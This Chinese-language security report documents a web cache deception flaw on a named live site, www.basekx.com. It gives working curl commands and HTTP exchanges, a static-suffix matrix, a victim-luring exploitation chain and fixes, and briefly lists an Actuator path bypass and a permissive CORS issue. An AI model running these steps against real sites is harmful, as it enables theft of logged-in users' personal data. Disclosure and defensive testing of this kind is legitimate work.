# basekx（www.basekx.com）静态扩展名路径缓存欺骗

## 结论

前置 CDN 只对「看起来是静态资源」的 URL 启用缓存：

- 正常动态 API：`GET /pro/p/app/conf` → `200 application/json` + `X-Cache: validate control`（显式绕过缓存）
- 追加静态后缀：`GET /pro/p/app/conf;.css` → 第 1 次 `X-Cache: UPDATING`，第 2 次 `200` + `Age: 23` + `X-Cache: HIT, policy, disk` + `Content-Type: application/json`，body 3925B
- 缓存键**不含** Cookie / Authorization：带 `Cookie: token=...` 播种的条目被无任何凭据的第三方 `HIT` 取回

## 前置条件

- 目标公网 HTTPS 可达（本例 `www.basekx.com`）
- 零凭据即可观察缓存规则
- 若要证明「账户数据」泄露，需要一个已登录受害者（携带 `token` cookie）在浏览器中访问该形变 URL
- 执行机有系统代理/TUN 时必须 `curl --noproxy '*'`，否则代理会归一化路径、改写头，产生假阴性

## 第 1 步：基线（证明缓存本来对该路径关闭）

```http
GET /pro/p/app/conf HTTP/1.1
Host: www.basekx.com
User-Agent: <UA>
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
X-Cache: validate control

{"code":0,"msg":"success","data":{...}}
```

判据：`X-Cache: validate control` = 该路由被 CDN 显式排除，不进缓存。

## 第 2 步：静态后缀绕过（UPDATING → HIT）

```bash
curl -sS --noproxy '*' --path-as-is -D - 'https://www.basekx.com/pro/p/app/conf;.css' -A "$UA"
```

第 1 次：

```http
HTTP/1.1 200 OK
Content-Type: application/json
X-Cache: UPDATING
```

第 2 次（同一 URL）：

```http
HTTP/1.1 200 OK
Age: 23
X-Cache: HIT, policy, disk
Content-Type: application/json

{"code":0,"msg":"success","data":{...}}   # 3925B
```

等价变体：`GET /pro/p/app/conf%3f.css` → 1st `UPDATING`，2nd `HIT` `Age: 25`。
（`%3f` 让「后缀」以 query 形式出现，部分 CDN 规则同样识别为静态资源。）

## 第 3 步：证明缓存键不含凭据

带凭据播种，再用完全无凭据的请求回读：

```bash
CB=$RANDOM$RANDOM
# 播种
curl -sS --noproxy '*' --path-as-is -D - -o /dev/null \
  'https://www.basekx.com/pro/p/banner/list;.css?cb=$CB' \
  -H 'Cookie: token=AAAA' -A "$UA"
# 期望：X-Cache: UPDATING

sleep 12
# 匿名回读（不带 Cookie，不带 Authorization）
curl -sS --noproxy '*' --path-as-is -D - \
  'https://www.basekx.com/pro/p/banner/list;.css?cb=$CB' -A "$UA"
```

```http
HTTP/1.1 200 OK
Age: 14
X-Cache: HIT, policy, disk

{"code":0,"msg":"success","data":[]}
```

`Authorization: Bearer bogus` 播种的条目同样被无 Authorization 请求 `HIT` 命中。
⇒ Cookie 与 Authorization 都不参与缓存键。

## 第 4 步：后缀矩阵（快速分类）

| 结果 | 后缀 |
|---|---|
| 可缓存（HIT） | `;.css` `;.js` `;.png` `;.html` `;.ico` `;.woff` `;.jpg` `;.svg` |
| 不缓存（validate control） | `;.txt` `;.json` `;.xml` `;.map` `;.php` `;.jsp` `;.asp` `;.gz` `;.tar` |

注意 `;.json` 不缓存但 `;.css` 缓存 —— 只测 `.json` 会误判为「不存在缓存欺骗」。

## 第 5 步：边界与阴性结果（必须记下来）

```http
GET /pro/u/user/infos;.css HTTP/1.1
Host: www.basekx.com
(无 token)
```

```http
HTTP/1.1 403 Forbidden
X-Cache: validate control, Status: 403
Content-Length: 0
```

- 43 条 `/pro/u/*` 在无 token 时全部 `403`；`alg=none` JWT（Authorization 头 / token 头 / Cookie 三种方式）仍 `403`
- 403/4xx 不入缓存，因此**在无有效账号条件下无法端到端演示账户 JSON 被读取**
- 一旦受害者在登录态访问 `<鉴权路由>;.css` 得到 `200`，同一规则就会把该 `200` 缓存成公共对象
- 其他前缀同样适用：`/futures/fapi/market/v1/public/symbol/list;.css` → `200` `UPDATING`（192646B JSON）
- TTL 实测：`/pro/p/app/conf;.css` 11 分钟后仍 `HIT` `Age: 631`

## 利用形态

1. 诱导/自动让已登录用户的浏览器请求 `https://www.basekx.com/<任意需鉴权 API 路径>;.css?...`：
   - 前端 XSS / 开放重定向链；
   - App 内 WebView 使用服务端下发的链接（运营配置项、消息详情）；
   - 第三方页面直接 `<img src>` / `fetch(..., {credentials:'include'})`（有 CORS 才算跨读，同站导航则用 top-level 跳转后由攻击者读缓存）。
2. 用户浏览器带上 `token` cookie → 源站返回 `200` 个人数据 → CDN 以静态对象身份缓存。
3. 攻击者对同一 URL（**含同一 query**）匿名 `curl` → `X-Cache: HIT` → 取回受害者数据。

## 修复建议

- 缓存决策不要只看 URL 后缀；对 `/pro`、`/futures` 等 API 前缀一律 `Cache-Control: no-store, private`，并在 CDN 侧以源站响应头优先于后缀规则。
- 缓存键包含 `Cookie` / `Authorization`（或对带凭据请求直接 bypass）。
- 归一化路径，拒绝含 `;` 的段与 `%3f` 伪装后缀。
- 4xx 不缓存只是兜底，不能作为唯一防线。

## 相关（同目标，未在本条重复验证）

- 网关 `/futures/fapi/market` 前缀 rewrite 未挂鉴权，`%61ctuator` 可匿名读 Actuator/health 与 springdoc `v3/v2 api-docs`（48 路径 / 71 schema）。
- `www.basekx.com` API 网关 CORS 任意 Origin 逐字反射 + `ACAC: true`，且 CDN 不按 `Vary: Origin` 分键。